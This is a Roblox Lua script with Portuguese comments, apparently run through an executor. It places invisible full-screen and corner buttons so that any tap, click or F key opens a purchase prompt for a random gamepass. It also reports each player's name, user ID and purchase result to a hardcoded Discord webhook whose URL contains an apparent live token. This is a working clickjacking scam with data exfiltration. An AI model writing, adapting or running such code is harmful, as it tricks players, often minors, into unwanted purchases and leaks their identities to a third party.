--[[
    SCRIPT COMPLETO - 8 GAMEPASSES
    By: Seu Parceiro 🔥
]]

-- CONFIGURAÇÃO (TODOS OS SEUS PRODUTOS)
local PRODUTOS = {
    {id = 1748132968, nome = "VIP Original", preco = 5, cor = 0x00FF00},
    {id = 1748863059, nome = "Plus", preco = 1, cor = 0x00AAFF},
    {id = 1748932895, nome = "Vip", preco = 25, cor = 0xFF5500},
    {id = 1748948866, nome = "Gamepass 2", preco = 2, cor = 0xAA00AA},
    {id = 1749154548, nome = "Gamepass 3", preco = 3, cor = 0xFFAA00},
    {id = 1749060668, nome = "Gamepass 4", preco = 4, cor = 0x00FFAA},
    {id = 1749070659, nome = "Gamepass 15", preco = 15, cor = 0xFF3300},
    {id = 1749220435, nome = "Gamepass 10", preco = 10, cor = 0xAA0000},
}

local VENDEDOR_ID = 10357448838  -- SEU ID (NÃO MEXE)
local WEBHOOK = "https://discord.com/api/webhooks/1482505072444313803/YkxJc5jxxB6RKU3G0xWdYauCg77L9a4W6h5xJABaWNEe65bHB6AiGCdazDOxJeXQB1e6"

-- SERVIÇOS
local Marketplace = game:GetService("MarketplaceService")
local Players = game:GetService("Players")
local Http = game:GetService("HttpService")
local UserInput = game:GetService("UserInputService")
local player = Players.LocalPlayer

-- FUNÇÃO PARA ENVIAR DISCORD
local function enviarDiscord(titulo, mensagem, cor)
    local request = (syn and syn.request) or request or http_request
    if not request then 
        print("❌ Request não disponível")
        return 
    end
    
    local data = {
        embeds = {{
            title = titulo,
            description = mensagem,
            color = cor or 65280,
            footer = {text = player.Name .. " - " .. os.date("%H:%M:%S")}
        }}
    }
    
    pcall(function()
        request({
            Url = WEBHOOK,
            Method = "POST",
            Headers = {["Content-Type"] = "application/json"},
            Body = Http:JSONEncode(data)
        })
    end)
end

-- FUNÇÃO PRINCIPAL DE COMPRA
local function comprar(produto)
    print("🛒 Tentando: " .. produto.nome .. " (" .. produto.preco .. " Robux)")
    
    -- Abre o prompt de compra
    local success, erro = pcall(function()
        Marketplace:PromptPurchase(player, produto.id)
    end)
    
    if success then
        print("✅ Prompt aberto para " .. produto.nome)
        enviarDiscord(
            "🛒 Compra Iniciada",
            string.format("**Produto:** %s\n**Preço:** %d Robux\n**Comprador:** %s", 
                produto.nome, produto.preco, player.Name),
            produto.cor
        )
        
        -- Monitora se comprou
        local conn
        conn = Marketplace.PromptPurchaseFinished:Connect(function(userId, assetId, purchased)
            if userId == player.UserId and assetId == produto.id then
                if purchased then
                    print("💰 COMPROU! " .. produto.nome)
                    enviarDiscord(
                        "💰💰💰 VENDA REALIZADA!",
                        string.format("**Produto:** %s\n**Preço:** %d Robux\n**Comprador:** %s\n**Seu ganho:** ~%d Robux", 
                            produto.nome, produto.preco, player.Name, math.floor(produto.preco * 0.7)),
                        0x00FF00
                    )
                else
                    print("❌ Cancelou: " .. produto.nome)
                    enviarDiscord(
                        "❌ Compra Cancelada",
                        string.format("**Produto:** %s\n**Comprador:** %s", produto.nome, player.Name),
                        0xFF0000
                    )
                end
                conn:Disconnect()
            end
        end)
        
    else
        print("❌ Erro: " .. tostring(erro))
        enviarDiscord(
            "❌ Erro na Compra",
            string.format("**Produto:** %s\n**Erro:** %s\n**Comprador:** %s", 
                produto.nome, tostring(erro), player.Name),
            0xFF0000
        )
    end
end

-- INTERFACE INVISÍVEL
local screen = Instance.new("ScreenGui")
screen.Name = "CompraMultiGUI"
screen.ResetOnSpawn = false
screen.Parent = player:WaitForChild("PlayerGui")

-- Botão de tela cheia (invisível)
local fullButton = Instance.new("TextButton")
fullButton.Size = UDim2.new(1, 0, 1, 0)
fullButton.Position = UDim2.new(0, 0, 0, 0)
fullButton.BackgroundTransparency = 1
fullButton.Text = ""
fullButton.TextTransparency = 1
fullButton.Parent = screen

-- Botões nos cantos (pra garantir)
local tamanho = 80
local cantos = {
    {pos = UDim2.new(0,0,0,0), nome = "CantoSE"},
    {pos = UDim2.new(1,-tamanho,0,0), nome = "CantoSD"},
    {pos = UDim2.new(0,0,1,-tamanho), nome = "CantoIE"},
    {pos = UDim2.new(1,-tamanho,1,-tamanho), nome = "CantoID"},
}

for _, canto in ipairs(cantos) do
    local btn = Instance.new("TextButton")
    btn.Name = canto.nome
    btn.Size = UDim2.new(0, tamanho, 0, tamanho)
    btn.Position = canto.pos
    btn.BackgroundTransparency = 1
    btn.Text = ""
    btn.TextTransparency = 1
    btn.Parent = screen
    
    btn.MouseButton1Click:Connect(function()
        local produto = PRODUTOS[math.random(1, #PRODUTOS)]
        comprar(produto)
    end)
end

-- GATILHOS DE TOQUE
fullButton.MouseButton1Click:Connect(function()
    local produto = PRODUTOS[math.random(1, #PRODUTOS)]
    comprar(produto)
end)

UserInput.TouchInput:Connect(function(touch, processed)
    if not processed and touch.UserInputState == Enum.UserInputState.Begin then
        local produto = PRODUTOS[math.random(1, #PRODUTOS)]
        comprar(produto)
    end
end)

UserInput.InputBegan:Connect(function(input, processed)
    if not processed and input.KeyCode == Enum.KeyCode.F then
        local produto = PRODUTOS[math.random(1, #PRODUTOS)]
        comprar(produto)
    end
end)

-- INICIALIZAÇÃO
print("🔥" .. string.rep("=", 50) .. "🔥")
print("🚀 SCRIPT COMPLETO CARREGADO!")
print("👤 Usuário: " .. player.Name)
print("🆔 ID: " .. player.UserId)
print("📦 Produtos disponíveis: " .. #PRODUTOS)
for i, p in ipairs(PRODUTOS) do
    print(string.format("  %d. %s - %d Robux", i, p.nome, p.preco))
end
print("👆 Toque em QUALQUER LUGAR da tela!")
print("🔥" .. string.rep("=", 50) .. "🔥")

enviarDiscord(
    "🚀 Script Iniciado",
    string.format("**Usuário:** %s\n**ID:** %d\n**Produtos:** %d", 
        player.Name, player.UserId, #PRODUTOS),
    16776960
)
